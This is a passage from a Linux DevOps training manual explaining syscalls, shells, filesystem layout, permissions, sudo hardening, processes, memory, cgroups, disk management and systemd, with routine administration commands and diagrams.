        DISK["NVMe / SSD / EBS"]
        NIC["NIC / SmartNIC"]
        GPU["GPU / TPU (AI Nodes)"]
    end

    SCHED --> CPU
    MM --> RAM
    DRV --> DISK
    DRV --> NIC
    DRV --> GPU
```

#### Syscall Execution Flow (Example: Spring Boot reading `application.yml`)

```mermaid
sequenceDiagram
    participant App as Spring Boot (JVM)
    participant Lib as glibc
    participant K as Linux Kernel (VFS + LSM)
    participant PC as Page Cache / NVMe

    App->>Lib: FileInputStream open & read
    Lib->>K: openat(AT_FDCWD, "/opt/nexus/config/application.yml", O_RDONLY)
    K->>K: Resolve dentry & inode, check DAC (rwx) + LSM (AppArmor/SELinux)
    K-->>Lib: Return file descriptor (fd=42)
    Lib->>K: read(42, buf, 4096)
    alt Page Cache Hit
        K->>PC: Copy bytes from RAM Page Cache to user buffer
    else Page Cache Miss
        K->>PC: Issue NVMe block read (process sleeps in state D)
        PC-->>K: DMA transfer complete + IRQ wakes process
    end
    K-->>Lib: Return byte count read
    Lib-->>App: Buffer populated (JVM continues in Ring 3)
```
> **Performance Insight:** Context-switching from Ring 3 to Ring 0 and back is cheap individually (tens to hundreds of nanoseconds) but costly at millions of syscalls per second. That is why high-throughput systems (Nginx, Kafka, Netty, Redis) minimize syscalls via `epoll`, `sendfile` (zero-copy), memory-mapped I/O (`mmap`), or **`io_uring`**.

### C. Observing Kernel Interactions

```bash
# Inspect live kernel ring buffer (hardware, drivers, OOM kills, AppArmor denials)
sudo dmesg -T --level=err,warn | tail -n 30

# Trace syscalls made by a command (great for debugging "file not found" or slow startup)
strace -f -e trace=openat,stat,connect ls /etc/hosts 2>&1 | head -n 25

# Check loaded kernel modules (e.g., overlay, br_netfilter, nvidia)
lsmod | head -n 20

# View kernel boot parameters
cat /proc/cmdline
```

---

## 1.3 Shell, Terminal, TTY, and PTY (Topic 5)

### A. Fundamentals

Beginners conflate **terminal**, **TTY/PTY**, and **shell**—separating them makes SSH bugs, Docker `-it` flags, and hang-ups crystal clear:

| Component | Role | Examples |
| :--- | :--- | :--- |
| **Terminal Emulator** | GUI/client program rendering characters, colors, and sending keystrokes | Windows Terminal, iTerm2, Alacritty, Kitty, VS Code terminal |
| **TTY / PTY** | Kernel teletype / pseudo-terminal device pair mediating line editing, echo, signals (`Ctrl+C` → `SIGINT`) | `/dev/tty1` (console), `/dev/pts/0` (SSH/terminal tab) |
| **Shell** | User-space command interpreter parsing syntax, expanding variables, spawning pipelines, running scripts | GNU **Bash** (5.3/5.2), `zsh`, `dash` (`/bin/sh` on Ubuntu/Debian), `ash` (Alpine) |

> **Why `/bin/sh` != `/bin/bash` Matters in CI/CD & Docker:**  
> On Ubuntu and Debian, `/bin/sh` is a symlink to **`dash`** (fast POSIX shell *without* arrays, `[[ ]]`, `pipefail`, or brace expansion). Scripts using Bash features with `#!/bin/sh` work on RHEL (where `/bin/sh` points to `bash`) and **break mysteriously on Ubuntu, Debian, and Alpine (`ash`)**. Always use `#!/usr/bin/env bash` for Bash scripts.

### B. Checking Shell Type and Standard Streams

Every Linux process inherits three standard file descriptors:
- `fd 0` — **`stdin`** (standard input)
- `fd 1` — **`stdout`** (standard output)
- `fd 2` — **`stderr`** (standard error)

```bash
# Confirm your active shell, PTY, and /bin/sh target
echo "Shell: $SHELL | Running: $BASH_VERSION"
tty
ls -l /bin/sh
```

---

## 1.4 The Linux Filesystem Hierarchy (FHS 3.0 + Modern `/usr` Merge) (Topic 6)

### A. Fundamentals

Unlike Windows drive letters (`C:\`, `D:\`), Linux mounts every storage device, network share, and virtual kernel interface into **one unified inverted tree** rooted at `/`.

```mermaid
flowchart TD
    ROOT["/ (Root Filesystem)"]
    ROOT --> BIN["/bin -> /usr/bin (Merged)"]
    ROOT --> SBIN["/sbin -> /usr/sbin (Merged)"]
    ROOT --> LIB["/lib -> /usr/lib (Merged)"]
    ROOT --> ETC["/etc (Host Config Files)"]
    ROOT --> USR["/usr (Read-only Vendor Binaries & Libs)"]
    ROOT --> VAR["/var (Mutable Data: logs, spool, container layers)"]
    ROOT --> OPT["/opt (Self-contained Apps: NexusFlow, JDK, agents)"]
    ROOT --> HOME["/home (User Dirs) & /root (Root Home)"]
    ROOT --> TMP["/tmp (World-writable Temp — often tmpfs)"]
    ROOT --> RUN["/run (Runtime Ephemeral State — tmpfs)"]
    ROOT --> SRV["/srv (Site Service Data)"]
    ROOT --> BOOT["/boot (Kernel, initrd, GRUB/EFI)"]
    ROOT --> VIRT["Virtual FS: /proc, /sys, /dev"]

    VAR --> VLOG["/var/log (Logs & journald)"]
    VAR --> VLIB["/var/lib (PostgreSQL, Docker, kubelet, apt)"]
    VAR --> VCACHE["/var/cache (Package caches)"]
```

| Path | Purpose | Persistence | Operational / Security Note |
| :--- | :--- | :--- | :--- |
| `/etc` | System & daemon configuration text files | Persistent | Back up; manage with Ansible (Phase 05); never store large binaries here |
| `/usr` | Vendor-installed binaries, libraries, docs | Persistent | **Modern `/usr`-merge:** `/bin`, `/sbin`, `/lib`, `/lib64` are symlinks into `/usr/*` on Ubuntu 24.04/26.04, Debian 13, and RHEL 10 |
| `/opt` | Third-party / org apps (`/opt/nexus-toolkit`, `/opt/jdk`) | Persistent | Keeps custom deployments cleanly separated from OS package manager paths |
| `/var/log` | Application, auth, kernel, and persistent `journald` logs | Persistent | Separate partition in production prevents runaway logs from crashing `/` |
| `/var/lib` | Stateful daemon data (PostgreSQL, Docker, containerd, kubelet) | Persistent | Size aggressively or attach dedicated EBS/NVMe volumes (Phase 11) |
| `/tmp` | Temporary files (cleaned periodically; mode `1777`) | Volatile/Cleaned | Mount `noexec,nosuid,nodev` when apps do not unpack native `.so` files there (check JVM/Python edge cases!) |
| `/run` | PID files, UNIX sockets (`docker.sock`, `systemd`), ephemeral state | `tmpfs` (RAM) | Cleared on every reboot; replaces legacy `/var/run` |
| `/proc` | **Virtual (`procfs`):** live kernel & process introspection | Kernel RAM | Not on disk; `df` ignores it; `cat /proc/meminfo`, `/proc/<pid>/environ` |
| `/sys` | **Virtual (`sysfs`):** kernel objects, devices, cgroups v2, CPU/NUMA | Kernel RAM | `/sys/fs/cgroup` drives container resource limits |
| `/dev` | **Virtual (`devtmpfs`):** block/char device nodes (`/dev/nvme0n1`, `/dev/null`, `/dev/nvidia0`) | Kernel RAM | Writing to `/dev/nvme0n1` directly overwrites raw disk blocks! |

---

## 1.5 File and Directory Operations, Inodes, and Links (Topic 7)

### A. Internal Mechanics: Inodes, Dentries, Hard Links vs. Symbolic Links

A Linux **filename does not live inside the file**. A directory is simply a special table mapping human-readable **names → inode numbers**. The **inode** stores metadata (file type, mode/permissions, owner UID, group GID, size, timestamps `mtime`/`ctime`/`atime`, link count, and pointers to disk data blocks).

```mermaid
flowchart LR
    D1["Directory Entry: app.log -> Inode 482910"] --> IN["Inode 482910 (uid=1001, mode=0640, links=2)"]
    D2["Directory Entry: app-hard.log -> Inode 482910"] --> IN
    IN --> BLK["Data Blocks on ext4/XFS"]
    SYM["Symlink: current -> /opt/nexus/releases/v1.4.2 (Inode 482999)"] -. "Stores target path string" .-> TARGET["/opt/nexus/releases/v1.4.2"]
```

| Property | Hard Link (`ln src dst`) | Symbolic Link (`ln -s src dst`) |
| :--- | :--- | :--- |
| **Points to** | Same **inode number** | Target **pathname string** |
| **Cross filesystems?** | **No** (inodes are per-filesystem) | **Yes** |
| **Link directories?** | **No** (blocked to prevent filesystem cycles) | **Yes** |
| **If original name deleted** | Data survives until **link count = 0 AND open fd count = 0** | Becomes a **dangling/broken symlink** |
| **Classic DevOps use** | Atomic deduplicated backups (`rsync --link-dest`) | Atomic zero-downtime release switches (`current -> releases/v2.1.0`), `/etc/systemd/system` enables |

> **Classic Production Gotcha — "I deleted a 40 GB log file and `df -h` is still 100% full!":**  
> Deleting (`unlink`) removes the directory entry, dropping the link count to `0`, **but the kernel frees blocks only after every process holding an open file descriptor closes it**. Fix by truncating (`: > /var/log/huge.log`) or signaling the daemon to reopen logs (`systemctl reload nginx` / `logrotate`), or locating open-deleted files via `sudo lsof +L1`.

### C. Essential Daily Operations

```bash
# 1. Inspect inode numbers and link counts
ls -lia /etc/hosts

# 2. Safe recursive find + null-delimited xargs (handles spaces/newlines in filenames!)
find /var/log -type f -name '*.log' -mtime +7 -size +10M -print0 | xargs -0 -r ls -lh

# 3. Redirections: stdout (1), stderr (2), discard, combine, append
curl -fsS http://127.0.0.1:8080/health > /tmp/health.json 2> /tmp/health.err
grep -rn "ERROR" /var/log/syslog > /tmp/errors.txt 2>&1

# 4. Atomic directory sync preserving permissions, symlinks, timestamps (dry-run first!)
rsync -avz --delete --dry-run /opt/nexus/config/ /var/backups/nexus-config/

# 5. Compressed archive (gzip) preserving permissions, with explicit inspect before extract
tar -czf nexus-config-2026-12-23.tar.gz -C /opt/nexus config
tar -tzf nexus-config-2026-12-23.tar.gz
```

---

## 1.6 Permissions, Ownership, Special Bits, ACLs, and LSMs (Topic 8)

### A. POSIX DAC Model (Discretionary Access Control)

Every inode carries three permission triads—**User/Owner (`u`)**, **Group (`g`)**, **Others (`o`)**—plus three special mode bits (**SUID**, **SGID**, **Sticky**).

| Bit | Octal | Meaning on a **File** | Meaning on a **Directory** |
| :--- | :---: | :--- | :--- |
| `r` (read) | `4` | Read file bytes | List filenames (`ls`) — **not** metadata without `x` |
| `w` (write) | `2` | Modify file bytes | Create, rename, or **delete** files inside (even read-only files!) |
| `x` (execute) | `1` | Run binary (or script if `r` also set) | Traverse/enter (`cd`) and access inodes inside |
| **SUID** (`u+s`) | `4000` | Run with **file owner's EUID** (e.g., `/usr/bin/passwd`, `/usr/bin/sudo`) | Ignored |
| **SGID** (`g+s`) | `2000` | Run with file group's EGID | **New files inherit the directory's group** (essential for shared team dirs!) |
| **Sticky** (`+t`) | `1000` | Ignored | Only file owner, dir owner, or `root` can delete/rename inside (e.g., `/tmp` is `1777`) |

**Common Production Modes:**
- `0600` — SSH private keys, `.env` secrets, credentials
- `0640` — App configs readable by owner (`root`) and service group (`nexusapp`), blocked for others
- `0644` — World-readable public config/static files
- `0700` — `~/.ssh`, private service directories
- `0750` — Service bin/config dirs (`root:nexusapp`)
- `2770` — Shared team/group workspace with SGID inheritance

**`umask` Calculation:**  
The kernel starts new files at `0666` (no execute bit by default) and new directories at `0777`, then masks off bits set in `umask`:
- `umask 0022` → files `0644`, dirs `0755` (standard default)
- `umask 0027` → files `0640`, dirs `0750` (hardened enterprise server default)
- `umask 0077` → files `0600`, dirs `0700` (strict secret/backup scripts)

### C. ACLs, Extended Attributes, and LSM Preview (AppArmor vs. SELinux)

When classic `u:g:o` cannot express "give user `auditor` read-only access to `/var/log/nexus` without changing group ownership", use **POSIX ACLs**:

```bash
# Grant read+traverse ACL to an auditor user on existing and future files (default ACL)
sudo setfacl -R -m u:auditor:rX /var/log/nexus
sudo setfacl -d -m u:auditor:rX /var/log/nexus
getfacl /var/log/nexus

# Make a critical file immutable (even root cannot delete until chattr -i!)
sudo chattr +i /etc/nexus/license.key
lsattr /etc/nexus/license.key

# Audit dangerous SUID/SGID binaries across the filesystem
sudo find / -xdev \( -perm -4000 -o -perm -2000 \) -type f 2>/dev/null | sort
```

> **Defense in Depth — DAC vs. MAC (LSMs):**  
> Even if a file is `0777`, a **Linux Security Module (LSM)** enforcing **Mandatory Access Control (MAC)** can block access:
> - **AppArmor** (Ubuntu 24.04/26.04, Debian 13): path-based profiles (`sudo aa-status`). Ubuntu 26.04 expands strict enforce modes for core services and unprivileged user namespaces.
> - **SELinux** (RHEL 9/10, Fedora, AL2023): label/type-based policies (`getenforce`, `ls -Z`, `ausearch -m avc`). Never run `setenforce 0` permanently in production—fix the label (`restorecon -Rv` / `semanage fcontext`).

---

## 1.7 Users, Groups, PAM, and Least-Privilege `sudo` (Topic 9)

### A. Identity Files & Mechanics

| File | Mode | Contents |
| :--- | :--- | :--- |
| `/etc/passwd` | `0644` | `username:x:UID:GID:comment:home:shell` (`x` means hash lives in shadow) |
| `/etc/shadow` | `0640` (`root:shadow`) | Password hash (`$y$` yescrypt on modern Ubuntu/Debian, `$6$` SHA-512), aging rules, `!`/`*` locked |
| `/etc/group` | `0644` | `groupname:x:GID:member1,member2` |
| `/etc/gshadow` | `0640` | Group passwords and admins |

**UID Ranges (Ubuntu/Debian convention; RHEL reserves `<1000` for system accounts):**
- `0` — `root` (superuser; bypasses DAC checks unless restricted by capabilities/LSMs)
- `1–999` — System/service accounts (`sshd`, `www-data`, `systemd-journal`, `nexusapp`) — created with **`/usr/sbin/nologin`** and no interactive password
- `1000+` — Regular human accounts (default `UID_MIN 1000` in `/etc/login.defs`)

### C. Creating Hardened Service & Human Accounts

```bash
# 1. Non-interactive system account for an application daemon (e.g., Spring Boot)
sudo groupadd --system nexusapp
sudo useradd --system \
  --gid nexusapp \
  --home-dir /opt/nexus \
  --no-create-home \
  --shell /usr/sbin/nologin \
  --comment "NexusFlow Application Service Account" \
  nexusapp

# 2. Human ops engineer account with dedicated group and locked password (SSH key only)
sudo useradd --create-home --shell /bin/bash --groups nexusops --comment "SRE Engineer" alice
sudo passwd -l alice   # Disable password login; enforce Ed25519 SSH key

# 3. Scoped least-privilege sudo drop-in (NEVER edit /etc/sudoers directly!)
sudo visudo -f /etc/sudoers.d/20-nexus-ops
# Contents:
#   %nexusops ALL=(root) /usr/bin/systemctl status nexus-*, /usr/bin/journalctl -u nexus-*
# Validate syntax safely before closing your root session:
sudo visudo -cf /etc/sudoers.d/20-nexus-ops

# 4. Inspect effective identity, UID/GID, groups, and allowed sudo commands
id alice
sudo -l -U alice
```

> **Security Warning — Never Use `chmod 777` or `NOPASSWD: ALL` as Shortcuts:**  
> Giving an application account `sudo` privileges or setting `chmod -R 777 /opt/nexus` converts a minor application RCE into instant full-host root compromise. Also watch **GTFOBins** escapes: allowing `sudo /usr/bin/vim`, `sudo /usr/bin/less`, or `sudo /usr/bin/find` grants an interactive root shell just as surely as `ALL`.

---

<!-- SOURCE: chapters/phase_01_linux/02_part2_processes_resources_disk.md -->

# Phase 01 (Part 2) — Processes, CPU, Memory, cgroups v2, and Disk Management

## 1.8 Process Management and Lifecycle (Topic 10)

### A. Fundamentals

A **program** is an inert binary on disk (for example, `/usr/bin/java` or `/usr/bin/python3`). A **process** is a live kernel execution instance possessing its own PID, virtual address space, open file descriptor table, signal handlers, credentials (UID/GID/capabilities), and cgroup/namespace membership.

**How processes are created (`fork` / `clone` + `execve`):**
1. The parent calls `clone()` (modern Linux implementation behind `fork()`) to duplicate itself using **Copy-on-Write (CoW)** memory pages—fast, nearly zero immediate RAM duplication.
2. The child typically calls `execve()` to replace its address space with the target binary.
3. Threads inside a single process (JVM worker threads, Python threads) are created via `clone()` sharing the same virtual address space (`TGID` = PID, distinct `TID` / LWP ID).

### B. Process States & Signal Lifecycle

```mermaid
stateDiagram-v2
    [*] --> Ready: "fork()/clone()"
    Ready --> Running: "EEVDF schedules on CPU"
    Running --> Ready: "Time slice expired / preempted"
    Running --> Sleeping_S: "Wait for event/socket (Interruptible)"
    Sleeping_S --> Ready: "Event arrived or signal"
    Running --> Sleeping_D: "Uninterruptible Disk/NFS I/O"
    Sleeping_D --> Ready: "I/O completed (cannot kill in D!)"
    Running --> Stopped_T: "SIGSTOP / Ctrl+Z"
    Stopped_T --> Ready: "SIGCONT"
    Running --> Zombie_Z: "exit() called; waits for parent wait()"
    Zombie_Z --> [*]: "Parent reaps exit status"
```

| State Code | Name | Operational Meaning |
| :---: | :--- | :--- |
| `R` | Running / Runnable | Executing on CPU or waiting in run queue |
| `S` | Interruptible Sleep | Normal idle wait (socket `epoll`, `sleep`, lock). Responds to signals |
| `D` | Uninterruptible Sleep | Blocked in kernel I/O (NVMe stall, hung NFS mount). **Even `kill -9` waits until I/O resolves!** |
| `T` | Stopped | Suspended by debugger or `SIGSTOP`/`Ctrl+Z` |
| `Z` | Zombie (Defunct) | Dead process consuming **0 RAM/CPU**, only a PID slot until its **parent** calls `wait()`. Fix by restarting/fixing the parent, *not* killing the zombie |

**Critical Signals:**

| Signal | Number | Catchable? | Proper DevOps Usage |
| :--- | :---: | :---: | :--- |
| `SIGHUP` | 1 | Yes | Traditionally terminal hangup; modern daemons (Nginx, `sshd`) **reload config** without dropping connections |
| `SIGINT` | 2 | Yes | Interactive cancel (`Ctrl+C`) |
| `SIGQUIT` | 3 | Yes | Core dump / JVM **thread dump** (`kill -3 <jvm_pid>`) |
| `SIGKILL` | 9 | **No** | Kernel forcefully terminates process immediately — **last resort** (no cleanup, corrupts WAL/locks/in-flight requests) |
| `SIGTERM` | 15 | Yes | Default `kill` signal — triggers **graceful shutdown** (Spring Boot drains requests, closes DB pool) |
| `SIGSTOP` / `SIGCONT` | 19 / 18 | No / Yes | Pause / resume process execution |

### C. Hands-On Process Inspection via `/proc` and CLI Tools

```bash
# 1. Process tree showing PID, PPID, user, state, CPU, RSS, command
ps -eo pid,ppid,user,stat,pcpu,pmem,rss,comm --sort=-pcpu | head -n 15
pstree -ap | head -n 30

# 2. Find zombie processes and their parents
ps -eo pid,ppid,stat,comm | awk '$3 ~ /^Z/'

# 3. Inspect a running process directly via procfs (PID 1 or any service PID)
PID=$(pgrep -xo sshd || echo 1)
cat "/proc/${PID}/status" | grep -E 'Name|State|VmRSS|VmSize|Threads|voluntary_ctxt_switches'
ls -l "/proc/${PID}/fd" | head -n 20        # Open file descriptors (check against limits!)
cat "/proc/${PID}/limits" | grep -E 'open files|processes'

# 4. Find who is holding a port or file open
sudo lsof -iTCP:8080 -sTCP:LISTEN -n -P
sudo ss -tlnp

# 5. Graceful stop first, never jump straight to -9
kill -TERM "${APP_PID}"
# Only if hung past graceful timeout:
# kill -KILL "${APP_PID}"

# 6. CPU scheduling priority (nice range: -20 highest to +19 lowest; default 0)
nice -n 10 tar -czf /var/backups/archive.tar.gz /srv/data
sudo renice -n 15 -p 12345
```

> **AI/Java Engineering Tip:** On a container or VM, sending `kill -3 <java_pid>` prints a full Java thread stack trace without stopping the app—invaluable for deadlocks. For Python FastAPI/Gunicorn/vLLM hangs, `py-spy dump --pid <pid>` (or `SIGUSR1` handler) reveals blocked event-loop frames without restarting inference workers.

---

## 1.9 CPU, Memory, OOM Killer, cgroups v2, and Namespaces (Topic 11)

### A. CPU Scheduling: EEVDF and `sched_ext`

> **Legacy vs. Modern Shift — CFS Replaced by EEVDF:**  
> Older DevOps manuals teach the *Completely Fair Scheduler (CFS)* as the default Linux scheduler. Starting in **Linux 6.6**, **EEVDF** (*Earliest Eligible Virtual Deadline First*) replaced CFS as the default `SCHED_NORMAL` scheduler. EEVDF pairs **eligibility** (tracking fair share lag) with **virtual deadlines**, improving latency responsiveness for interactive workloads, microservices, and request-serving APIs without brittle tuning heuristics. Furthermore, **Linux 6.12** merged **`sched_ext`**, enabling custom BPF-written CPU schedulers (with EEVDF acting as the safe fallback if a BPF scheduler unloads or faults)—available on Debian 13, RHEL 10, and Ubuntu 26.04 LTS.

**Decoding Load Average Correctly:**  
`uptime` prints three exponentially damped moving averages (1, 5, 15 minutes). **Crucially, on Linux, load average counts BOTH runnable CPU tasks (`R`) AND uninterruptible I/O wait tasks (`D`).**
- On a **4-vCPU** host: load `4.0` = ~100% saturated capacity; load `12.0` = 3× overloaded queue (or 8 threads stuck in disk/NFS `D` state!).
- Always pair `uptime` with `vmstat 1 5` (`r` runnable, `b` blocked in D-state, `us`/`sy`/`id`/`wa`/`st` CPU steal on cloud VMs!).

### B. Virtual Memory, Page Cache, Swap, and the OOM Killer

Linux treats **unused RAM as wasted RAM**. It opportunistically caches disk blocks in the **Page Cache** (`buff/cache`). Developers panic seeing `free` = `250 MiB` on a 16 GiB server—**always read `available`, NOT `free`!**

```mermaid
flowchart LR
    PROC["Process Virtual Memory (VSZ)"]
    PROC --> ANON["Anonymous Pages (JVM Heap, Python Objects, Stack)"]
    PROC --> FILE["File-Backed Pages (Shared Libs, mmap'd Model Weights)"]
    ANON --> RAM["Physical RAM"]
    ANON -. "Swap-out under pressure" .-> SWAP["Swap Space (Disk/zram)"]
    FILE --> PC["Kernel Page Cache (Reclaimable!)"]
    PC --> RAM
    RAM --> OOM{"Mem + Swap Exhausted?"}
    OOM -- "Yes (host or cgroup v2)" --> KILL["OOM Killer picks highest oom_score -> SIGKILL (exit 137)"]
```

| Metric | Meaning | Trap to Avoid |
| :--- | :--- | :--- |
| **VSZ** (`VIRT`) | Total *virtual* address reservations (incl. `mmap` and lazy allocations) | Huge VSZ (e.g., 50 GB for a 2 GB Java or LLM process) is normal—not real RAM usage |
| **RSS** (`RES`) | Physical RAM currently resident, **including shared libraries** | Summing RSS across 20 worker processes double-counts shared `.so` pages |
| **PSS** | Proportional Set Size (`private + shared / N`) | Accurate metric for memory sizing multi-worker apps (`/proc/<pid>/smaps_rollup`) |
| **`available`** | Estimate of RAM immediately usable by new apps without swapping | **True headroom metric** shown by `free -h` |

**Memory Pressure, Swap, and `vm.swappiness`:**
- `vm.swappiness` (default `60`, range `0–200` on modern kernels): guides preference for swapping anonymous pages vs. dropping Page Cache. Latency-sensitive databases (PostgreSQL, Redis) and Kubernetes nodes generally minimize/disable disk swap (`vm.swappiness=1` or swap off on K8s unless explicitly configured via `NodeSwap`), while general VMs benefit from a small swapfile or compressed `zram` as an early warning cushion before abrupt OOM kills.
- **OOM Killer (`exit code 137 = 128 + 9`):** Ranks processes via `/proc/<pid>/oom_score`, adjusted by `/proc/<pid>/oom_score_adj` (`-1000` immune to `+1000` kill first). Protect critical daemons (`sshd`, `systemd-journald`) and remember: **inside Docker/Kubernetes, cgroup v2 `memory.max` triggers a cgroup-local OOM kill even when the host still has free RAM.**

### C. Namespaces & cgroups v2 (Your Bridge to Docker & Kubernetes)

Containers are **not** miniature virtual machines. They are ordinary Linux processes wrapped in two kernel features:
- **Namespaces** (what a process can **see**): `pid`, `net`, `mnt`, `ipc`, `uts` (hostname), `user`, `cgroup`, `time`.
- **cgroups v2** (unified hierarchy at `/sys/fs/cgroup` — what a process can **consume**): `cpu.max`, `memory.max`, `memory.high` (soft throttle), `io.max`, `pids.max`, plus **PSI** (*Pressure Stall Information* at `/proc/pressure/{cpu,memory,io}`!).

```bash
# Inspect CPU count, memory headroom, PSI stall metrics, and cgroups v2 hierarchy
nproc
free -h
cat /proc/pressure/memory /proc/pressure/cpu /proc/pressure/io
vmstat 1 5
ls /sys/fs/cgroup | head -n 15

# Spot OOM kills in kernel logs
sudo journalctl -k -g "Out of memory|Killed process" --since "7 days ago"

# Tune swappiness temporarily vs persistently (example for DB/app host)
sudo sysctl -n vm.swappiness
# Persistent: /etc/sysctl.d/90-nexus-memory.conf -> vm.swappiness = 10
```

> **JVM & AI Workload Memory Traps:**  
> 1. **Java 25 JVM:** Total process RSS = `-Xmx` (heap) + Metaspace + Direct ByteBuffers + Thread stacks (`-Xss` × threads) + GC/CodeCache overhead. Size `-Xmx` to ~65–75% of the cgroup/VM memory limit, *never* 100%.  
> 2. **Python / PyTorch / vLLM:** `mmap`-loaded safetensors weights live in **Page Cache**, while pinned host memory + CUDA allocator caches live outside Python's `gc`. Always monitor container/host `memory.current` + `nvidia-smi` together.

---

## 1.10 Disk Management, Filesystems, LVM, and `/etc/fstab` (Topic 12)

### A. Storage Stack Architecture

```mermaid
flowchart TB
    APP["Application I/O (read/write/fsync)"]
    VFS["VFS + Page Cache"]
    FS["Filesystem: ext4 / XFS / btrfs"]
    LVM["LVM Layer: Logical Volume (LV) -> Volume Group (VG) -> Physical Volume (PV)"]
    PART["Partition Table: GPT (UEFI / >2 TiB) or MBR (Legacy <=2 TiB)"]
    DEV["Block Device: /dev/nvme0n1, /dev/sda, /dev/xvda (AWS EBS)"]
    APP --> VFS --> FS --> LVM --> PART --> DEV
```

### E. Filesystem Comparison (`ext4` vs. `XFS` vs. `btrfs`)

| Feature | **ext4** | **XFS** | **btrfs** |
| :--- | :--- | :--- | :--- |
| **Default on** | Ubuntu 24.04/26.04, Debian 13 | RHEL 9/10, CentOS Stream, AL2023 | Fedora / openSUSE / specialized hosts |
| **Shrink online/offline?** | Offline shrink **supported** | **Cannot shrink** (grow only!) | Online shrink supported |
| **Large files / parallel I/O** | Excellent up to tens of TiB | **Best-in-class** high-concurrency metadata & huge datasets | Good; CoW overhead on DB random writes |
| **Snapshots / checksums** | No native (use LVM snapshots) | No native (use LVM snapshots) | Native CoW snapshots & data checksums |
| **Best DevOps fit** | General app servers, root OS | Databases, Kafka logs, ML/data lakes, huge volumes | Dev workstations, backup targets, experimental storage |

> **LVM Advantage in Production:** Using Logical Volume Manager (**PV → VG → LV**) lets you add a new cloud disk (`pvcreate`), fold it into the volume group (`vgextend`), and **expand `/var/lib/postgresql` live with zero downtime** (`lvextend -r -L +50G /dev/vg_data/lv_pg`). Always mount volumes in `/etc/fstab` using **UUIDs** (`blkid`), never `/dev/sdb1`, because device letters can reorder across reboots!

### C. Essential Disk Commands & Safe `/etc/fstab` Editing

```bash
# 1. Inspect topology, partitions, UUIDs, filesystem types, mountpoints
lsblk -o NAME,SIZE,TYPE,FSTYPE,UUID,MOUNTPOINT

# 2. Check byte space AND inode exhaustion (common hidden outage!)
df -hT
df -ih

# 3. Find top directories consuming space (do NOT cross filesystems: -x)
sudo du -xh --max-depth=2 /var | sort -hr | head -n 15

# 4. Monitor disk latency and saturation (from sysstat package)
iostat -xz 1 3

# 5. LVM inspection & live online expansion example (verify VG free space first!)
sudo pvs && sudo vgs && sudo lvs
# sudo pvcreate /dev/nvme2n1
# sudo vgextend vg_data /dev/nvme2n1
# sudo lvextend -r -L +20G /dev/vg_data/lv_varlog

# 6. Safe /etc/fstab entry using UUID + nofail (prevents boot hang if data disk detaches!)
# UUID=12345678-9abc-def0-1234-56789abcdef0  /var/lib/nexus  ext4  defaults,noatime,nofail  0  2
# ALWAYS validate before rebooting:
sudo findmnt --verify --verbose
sudo mount -a
```

> **RAID & Backups Reality Check:** Hardware/software RAID (`mdadm`) protects against **disk failure**, NOT accidental `rm -rf`, ransomware, corruption, or region loss. RAID is **availability**, never a substitute for immutable off-host backups (Phase 04 & 20).

---

*Continue to Part 3 (`systemd`, Package Management, OpenSSH 9.6/10.2, `journalctl` / Chrony, Cron vs. Timers, and Environment Variables).*

---

<!-- SOURCE: chapters/phase_01_linux/03_part3_systemd_pkg_ssh_logs_cron.md -->

# Phase 01 (Part 3) — `systemd`, Packages, OpenSSH, Logs, Cron/Timers, and Environment Variables

## 1.11 `systemd` and Service Management (Topic 13)

### A. Fundamentals

On modern server distributions (Ubuntu 24.04/26.04, Debian 13, RHEL 9/10), **`systemd`** runs as **PID 1**—the first user-space process launched by the kernel and the parent/reaper of orphaned processes. Compared to legacy SysVinit shell scripts (sequential, PID-file fragile, weak isolation), `systemd` provides:
- **Parallelized dependency-based boot** using targets (replacing runlevels 0–6).
- **Socket and timer activation** (start daemons lazily on traffic or calendar schedules).
- **Automatic cgroup v2 isolation & resource limits** (`MemoryMax=`, `CPUQuota=`, `TasksMax=`).
- **Built-in security sandboxing** (`ProtectSystem=strict`, `NoNewPrivileges=true`, `CapabilityBoundingSet=`).
- **Structured binary logging** (`systemd-journald`).
- **Soft-reboot support** (recent `systemd` & RHEL 10.1+): restarts user space without re-running firmware/kernel boot cycles for faster patching.

### B. Boot & Unit Lifecycle Architecture

```mermaid
flowchart LR
    UEFI["UEFI / Firmware"] --> BOOT["Bootloader (GRUB2 / systemd-boot)"]
    BOOT --> KERN["Linux Kernel + initramfs"]
    KERN --> PID1["systemd (PID 1)"]
    PID1 --> SYSINIT["sysinit.target (mounts, udev, journald, cryptsetup)"]
    SYSINIT --> BASIC["basic.target (sockets, timers, paths)"]
    BASIC --> NET["network-online.target & ssh.socket / sshd"]
    NET --> MULTI["multi-user.target (Servers: Spring Boot, Nginx, DB)"]
    MULTI -. "Desktops only" .-> GUI["graphical.target"]
```

**Core Unit Types:** `.service` (daemons/oneshot jobs), `.socket` (socket activation), `.timer` (scheduled triggers), `.target` (sync groups), `.mount` (filesystems), `.slice` (cgroup resource trees).

**Unit Precedence (Highest Wins):**
1. `/etc/systemd/system/<unit>.d/*.conf` — **Admin drop-in overrides** (always use `systemctl edit` — survives package upgrades!)
2. `/etc/systemd/system/<unit>` — Custom local units
3. `/run/systemd/system/` — Runtime ephemeral units
4. `/usr/lib/systemd/system/` — Vendor/package units (**never edit directly**; overwritten on upgrade!)

**Service `Type=` Quick Reference:**
- `simple` (default): main process stays in foreground; considered started immediately after `fork`.
- `exec`: like `simple`, but waits until `execve()` succeeds before reporting active (catches missing binaries!).
- `notify`: service sends `READY=1` via `sd_notify` once initialized (zero-race readiness for Nginx, PostgreSQL, modern Spring Boot/FastAPI wrappers).
- `forking`: legacy daemon that forks and exits parent (requires `PIDFile=`).
- `oneshot`: short-lived script that exits cleanly (ideal target for `.timer` units).

### C. Production Commands & Hardened Spring Boot / App Unit

```bash
# Inspect boot timing and slowest units
systemd-analyze
systemd-analyze blame | head -n 15
systemd-analyze critical-chain

# Day-to-day lifecycle commands
sudo systemctl daemon-reload                # Required after editing any unit or drop-in
sudo systemctl enable --now nexus-app       # Enable on boot AND start immediately
sudo systemctl status nexus-app --no-pager
sudo systemctl edit nexus-app               # Creates /etc/systemd/system/nexus-app.service.d/override.conf

# Audit unit security exposure score (0.0 safest -> 10.0 wide open!)
systemd-analyze security ssh.service | tail -n 10
systemd-analyze verify /etc/systemd/system/nexus-app.service
```

*Filename:* `/etc/systemd/system/nexus-app.service` *(also included in project toolkit)*

```ini
[Unit]
Description=NexusFlow Sample Application Service
Documentation=https://nexusflow.example/docs
After=network-online.target
Wants=network-online.target

[Service]
Type=exec
User=nexusapp
Group=nexusapp
WorkingDirectory=/opt/nexus/app
EnvironmentFile=-/etc/nexus/app.env
